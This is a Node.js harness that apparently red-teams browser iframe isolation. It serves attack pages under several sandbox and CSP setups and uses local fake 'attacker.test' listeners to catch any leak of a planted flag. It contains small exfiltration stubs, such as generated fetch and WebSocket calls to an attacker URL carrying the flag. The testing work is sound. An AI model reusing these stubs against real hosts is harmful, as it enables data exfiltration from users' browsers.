import { spawn } from 'node:child_process';
import crypto from 'node:crypto';
import dgram from 'node:dgram';
import fs from 'node:fs';
import http from 'node:http';
import net from 'node:net';
import os from 'node:os';
import path from 'node:path';
import { chromium } from 'playwright';
import { VECTORS } from './vectors.mjs';

const HOST = 'http://localhost:8500';
const SANDBOX = 'http://127.0.0.1:8501';
const CONCURRENCY = Number(process.env.CONCURRENCY ?? 12);
const SETTLE_MS = Number(process.env.SETTLE_MS ?? 700);
const OBSERVE_MS = Number(process.env.ATTACK_TIMEOUT_MS ?? 1300);
const HEADLESS = process.env.HEADLESS === '1';
const INNER_CSP = "default-src 'none'; script-src 'unsafe-inline' 'unsafe-eval' 'wasm-unsafe-eval'; style-src 'unsafe-inline'; img-src data: blob:; font-src data:; media-src data: blob:; form-action 'none'; base-uri 'none'; frame-src 'none'; child-src 'none'; worker-src 'none'; manifest-src 'none'; webrtc 'block'";
const PERMISSIVE = 'allow-scripts allow-same-origin allow-popups allow-popups-to-escape-sandbox allow-top-navigation allow-forms allow-downloads allow-modals';

const SETUPS = {
  top_level: { direct: true },
  control: { sandbox: PERMISSIVE },
  allowlist_permissive: { sandbox: PERMISSIVE, allowlist: '()' },
  isolated: { sandbox: 'allow-scripts', allowlist: '()', csp: `${INNER_CSP}; sandbox allow-scripts`, hostCsp: `default-src 'none'; frame-src ${SANDBOX}` },
};
const SETUP_NAMES = Object.keys(SETUPS);

const WINDOWS = process.platform === 'win32';
const windowsPath = name => {
  const programDirs = [process.env.ProgramFiles, process.env['ProgramFiles(x86)'], process.env.LOCALAPPDATA].filter(Boolean);
  const relative = name === 'edge' ? 'Microsoft/Edge/Application/msedge.exe' : 'Google/Chrome/Application/chrome.exe';
  return programDirs.map(dir => path.join(dir, relative)).find(file => fs.existsSync(file));
};
const browsers = (process.env.BROWSERS?.split(',') ?? ['chrome', 'edge'])
  .map(name => [name, process.env[`${name.toUpperCase()}_PATH`] ?? (WINDOWS ? windowsPath(name) : undefined)]);
for (const [name, executable] of browsers) {
  if (!executable || !fs.existsSync(executable)) throw new Error(`${name} executable not found: ${executable}`);
}

const customDir = path.resolve('attacks');
const custom = fs.readdirSync(customDir).filter(name => name.endsWith('.html')).sort().map(name => ({
  name: `custom/${name}`,
  make: (url, port, flag, attacker) => fs.readFileSync(path.join(customDir, name), 'utf8')
    .replaceAll('{{FLAG}}', flag)
    .replaceAll('{{ATTACKER}}', attacker),
}));
const attacks = [...Object.entries(VECTORS).map(([name, make]) => ({ name: `builtin/${name}`, make })), ...custom]
  .filter(attack => attack.name.includes(process.env.ATTACK_FILTER ?? ''));
if (attacks.length > 199) throw new Error('Too many attacks for the port layout');

const portOf = (b, s, a) => 20000 + b * 1000 + s * 200 + a;
const hostOf = (b, s, a) => `p${b}-${s}-${a}.attacker.test`;
const HOST_PATTERN = /p(\d+)-(\d+)-(\d+)\.attacker\.(?:test|example)/g;

const evidence = new Map();
const record = (b, s, a, transport, data = '') => {
  const key = `${b}/${s}/${a}`;
  if (!evidence.has(key)) evidence.set(key, []);
  evidence.get(key).push(`${transport} ${String(data).slice(0, 120)}`.trim());
};

const listen = (server, port, host) => new Promise((resolve, reject) => {
  server.once('error', reject);
  server.listen(port, host, resolve);
});
const closers = [];
for (let b = 0; b < browsers.length; b++) for (let s = 0; s < SETUP_NAMES.length; s++) for (let a = 0; a < attacks.length; a++) {
  const port = portOf(b, s, a);
  const tcp = net.createServer(socket => {
    record(b, s, a, 'tcp');
    socket.once('data', data => {
      record(b, s, a, 'tcp-data', data.toString('latin1').split('\r\n')[0]);
      socket.end('HTTP/1.1 204 No Content\r\nContent-Length: 0\r\nConnection: close\r\n\r\n');
    });
    socket.on('error', () => {});
  });
  const udp = dgram.createSocket('udp4');
  udp.on('message', data => record(b, s, a, 'udp', `${data.length}B`));
  await listen(tcp, port, '127.0.0.1');
  await new Promise(resolve => udp.bind(port, '127.0.0.1', resolve));
  closers.push(() => tcp.close(), () => udp.close());
}

const flags = new Map();
const handler = (req, res) => {
  const url = new URL(req.url, 'http://x');
  const [, kind, b, s, a] = url.pathname.split('/');
  if (kind === 'leak') {
    const offset = Number(b) - 20000;
    record(Math.floor(offset / 1000), Math.floor((offset % 1000) / 200), offset % 200, 'same-origin', url.search);
    res.writeHead(200, { 'content-type': 'text/html', 'supports-loading-mode': 'credentialed-prerender' });
    return res.end('<!doctype html>');
  }
  if (kind === 'noheader') {
    const u = url.searchParams.get('u');
    if (b === 'page') {
      res.writeHead(200, { 'content-type': 'text/html' });
      return res.end(`<!doctype html><script>fetch('${u}')</script>`);
    }
    res.writeHead(200, { 'content-type': 'text/javascript' });
    return res.end(url.searchParams.get('ws') ? `new WebSocket('${u.replace('http', 'ws')}')` : `fetch('${u}')`);
  }
  const setup = SETUPS[SETUP_NAMES[s]];
  const attack = attacks[a];
  if (!setup || !attack) return res.writeHead(404).end();
  if (kind === 'host') {
    const headers = { 'content-type': 'text/html' };
    if (setup.hostCsp) headers['content-security-policy'] = setup.hostCsp;
    res.writeHead(200, headers);
    return res.end(`<!doctype html><iframe sandbox="${setup.sandbox}" style="width:300px;height:300px" src="${SANDBOX}/app/${b}/${s}/${a}"></iframe>`);
  }
  const headers = { 'content-type': 'text/html', 'cache-control': 'no-store' };
  if (setup.allowlist) headers['connection-allowlist'] = setup.allowlist;
  if (setup.csp) headers['content-security-policy'] = setup.csp;
  res.writeHead(200, headers);
  const attacker = `http://${hostOf(b, s, a)}:${portOf(+b, +s, +a)}`;
  const flag = flags.get(`${b}/${s}/${a}`);
  res.end(`<!doctype html><meta charset="utf-8">${attack.make(`${attacker}/leak?flag=${flag}`, portOf(+b, +s, +a), flag, attacker)}`);
};
const hostServer = http.createServer(handler);
const sandboxServer = http.createServer(handler);
await listen(hostServer, 8500, '127.0.0.1');
await listen(sandboxServer, 8501, '127.0.0.1');

const tempDir = fs.mkdtempSync(path.join(os.tmpdir(), 'web-isolation-redteam-'));
const externalLog = path.join(tempDir, 'external.log');
fs.writeFileSync(path.join(tempDir, 'xdg-open'), `#!/bin/sh\nprintf '%s\\n' "$*" >> '${externalLog}'\n`, { mode: 0o755 });

const DISPLAY = ':97';
const xvfb = HEADLESS || WINDOWS ? null : spawn('Xvfb', [DISPLAY, '-screen', '0', '1280x1024x24', '-nolisten', 'tcp'], { stdio: 'ignore' });
if (xvfb) {
  const deadline = Date.now() + 60000;
  while (!fs.existsSync(`/tmp/.X11-unix/X${DISPLAY.slice(1)}`)) {
    if (Date.now() > deadline || xvfb.exitCode !== null) throw new Error('Xvfb did not start');
    await new Promise(resolve => setTimeout(resolve, 100));
  }
}

const readEvents = file => {
  const log = fs.readFileSync(file, 'latin1');
  const start = log.indexOf('"events"');
  return start < 0 ? '' : log.slice(start);
};

const TIMED_OUT = Symbol('timed out');
const withLimit = async (work, ms) => {
  let timer;
  const result = await Promise.race([work.catch(() => {}), new Promise(resolve => { timer = setTimeout(resolve, ms, TIMED_OUT); })]);
  clearTimeout(timer);
  return result === TIMED_OUT;
};
const hung = [];

const confined = (name, realPath) => {
  const shim = path.join(tempDir, 'xdg-open');
  const dirs = [...new Set(fs.readFileSync(realPath, 'latin1').match(/\/nix\/store\/[^:'"\s]*xdg-utils[^:'"\s/]*\/bin/g) ?? [])];
  if (!dirs.length) throw new Error(`No xdg-utils found in the ${name} wrapper`);
  const binds = dirs.map(dir => `--ro-bind '${shim}' '${dir}/xdg-open'`).join(' ');
  const launcher = path.join(tempDir, `${name}-confined`);
  fs.writeFileSync(launcher, `#!/bin/sh\nexec bwrap --dev-bind / / --tmpfs /run/user/${process.getuid()} ${binds} '${realPath}' "$@"\n`, { mode: 0o755 });
  return launcher;
};

const runBrowser = async ([name, realPath], b) => {
  const executablePath = WINDOWS ? realPath : confined(name, realPath);
  for (let s = 0; s < SETUP_NAMES.length; s++) {
    if (process.env.ONLY_SETUP && process.env.ONLY_SETUP !== SETUP_NAMES[s]) continue;
    // A fresh normal profile per setup: preconnect and manifest fetches don't fire in incognito contexts.
    const netlog = path.join(tempDir, `${name}-${s}.json`);
    const context = await chromium.launchPersistentContext(path.join(tempDir, `${name}-${s}-profile`), {
      executablePath,
      headless: HEADLESS,
      env: WINDOWS ? process.env : { ...process.env, DISPLAY, PATH: `${tempDir}:${process.env.PATH}` },
      ignoreDefaultArgs: ['--disable-background-networking', '--disable-field-trial-config'],
      args: [
        '--host-resolver-rules=MAP *.attacker.test 127.0.0.1',
        `--log-net-log=${netlog}`,
      ],
      viewport: { width: 400, height: 400 },
    });
    const queue = attacks.map((_, a) => a);
    const runProbe = async a => {
      flags.set(`${b}/${s}/${a}`, `FLAG_${crypto.randomBytes(12).toString('hex')}`);
      return withLimit((async () => {
        const page = await context.newPage();
        page.on('popup', popup => setTimeout(() => popup.close().catch(() => {}), OBSERVE_MS));
        await page.goto(`${SETUPS[SETUP_NAMES[s]].direct ? `${SANDBOX}/app` : `${HOST}/host`}/${b}/${s}/${a}`, { timeout: 5000 }).catch(() => {});
        await page.waitForTimeout(SETTLE_MS).catch(() => {});
        await page.mouse.click(100, 100).catch(() => {});
        await page.waitForTimeout(OBSERVE_MS / 2).catch(() => {});
        await page.mouse.click(100, 100).catch(() => {});
        await page.waitForTimeout(OBSERVE_MS / 2).catch(() => {});
        await page.close().catch(() => {});
      })(), 12000);
    };
    const retries = [];
    await Promise.all(Array.from({ length: CONCURRENCY }, async () => {
      while (queue.length) {
        const a = queue.shift();
        if (await runProbe(a)) retries.push(a);
      }
    }));
    for (const a of retries) {
      if (await runProbe(a)) {
        const label = `${name} ${SETUP_NAMES[s]} ${attacks[a].name}`;
        hung.push(label);
        console.error(`HUNG ${label}`);
      }
    }
    await withLimit(context.close(), 15000);
    for (const [, pb, ps, a] of readEvents(netlog).matchAll(HOST_PATTERN)) {
      if (+pb === b && +ps === s) record(b, s, +a, 'netlog');
    }
  }
};

const started = Date.now();
let exitCode = 0;
const results = {};
try {
  await Promise.all(browsers.map(runBrowser));
  await new Promise(resolve => setTimeout(resolve, 500));
  if (fs.existsSync(externalLog)) {
    for (const [, b, s, a] of fs.readFileSync(externalLog, 'utf8').matchAll(HOST_PATTERN)) record(+b, +s, +a, 'external-handler');
  }

  browsers.forEach(([name], b) => {
    const hitsFor = s => attacks.flatMap((attack, a) => {
      const hits = evidence.get(`${b}/${s}/${a}`);
      return hits ? [[attack.name, [...new Set(hits)]]] : [];
    });
    const perSetup = Object.fromEntries(SETUP_NAMES.map((setup, s) => [setup, Object.fromEntries(hitsFor(s))]));
    const unproven = attacks.map(attack => attack.name).filter(attack => !perSetup.control[attack] && !perSetup.top_level[attack]);
    const frameOnly = attacks.map(attack => attack.name).filter(attack => !perSetup.control[attack] && perSetup.top_level[attack]);
    results[name] = { ...perSetup, frameOnly, unproven };
    for (const [attack, hits] of Object.entries(perSetup.isolated)) {
      exitCode = 1;
      console.error(`FAIL ${name} ${attack}: ${hits.join(' | ')}`);
    }
    if (attacks.some(attack => attack.name === 'builtin/fetch') && !perSetup.control['builtin/fetch']?.includes('netlog')) {
      exitCode = 1;
      console.error(`BROKEN ${name}: the control did not detect builtin/fetch on both the socket and the network log`);
    }
    console.log(`${name}: top_level ${Object.keys(perSetup.top_level).length}, control ${Object.keys(perSetup.control).length}/${attacks.length}, allowlist_permissive ${Object.keys(perSetup.allowlist_permissive).length}, isolated ${Object.keys(perSetup.isolated).length}`);
    console.log(`  allowlist_permissive leaks: ${Object.keys(perSetup.allowlist_permissive).join(', ') || 'none'}`);
    console.log(`  fired only at top level: ${frameOnly.join(', ') || 'none'}`);
    console.log(`  unproven (fired in no control): ${unproven.join(', ') || 'none'}`);
  });
  if (hung.some(label => label.includes(' isolated '))) {
    exitCode = 1;
    console.error('BROKEN: an isolated probe hung, so it was not fully observed');
  }
  results.hung = hung;
  if (WINDOWS) console.log('External protocol launches are not observed on Windows, so external_* probes prove nothing here.');
  if (!process.env.ONLY_SETUP) fs.writeFileSync(WINDOWS ? 'results-windows.json' : 'results.json', JSON.stringify(results, null, 1));
} finally {
  xvfb?.kill();
  closers.forEach(close => close());
  hostServer.close();
  sandboxServer.close();
  hostServer.closeAllConnections();
  sandboxServer.closeAllConnections();
  fs.rmSync(tempDir, { recursive: true, force: true, maxRetries: 5, retryDelay: 500 });
}
console.log(`\n${((Date.now() - started) / 1000).toFixed(0)}s, ${HEADLESS ? 'headless' : WINDOWS ? 'headed on the desktop' : `headed on private display ${DISPLAY}`}, exit ${exitCode}`);
process.exit(exitCode);
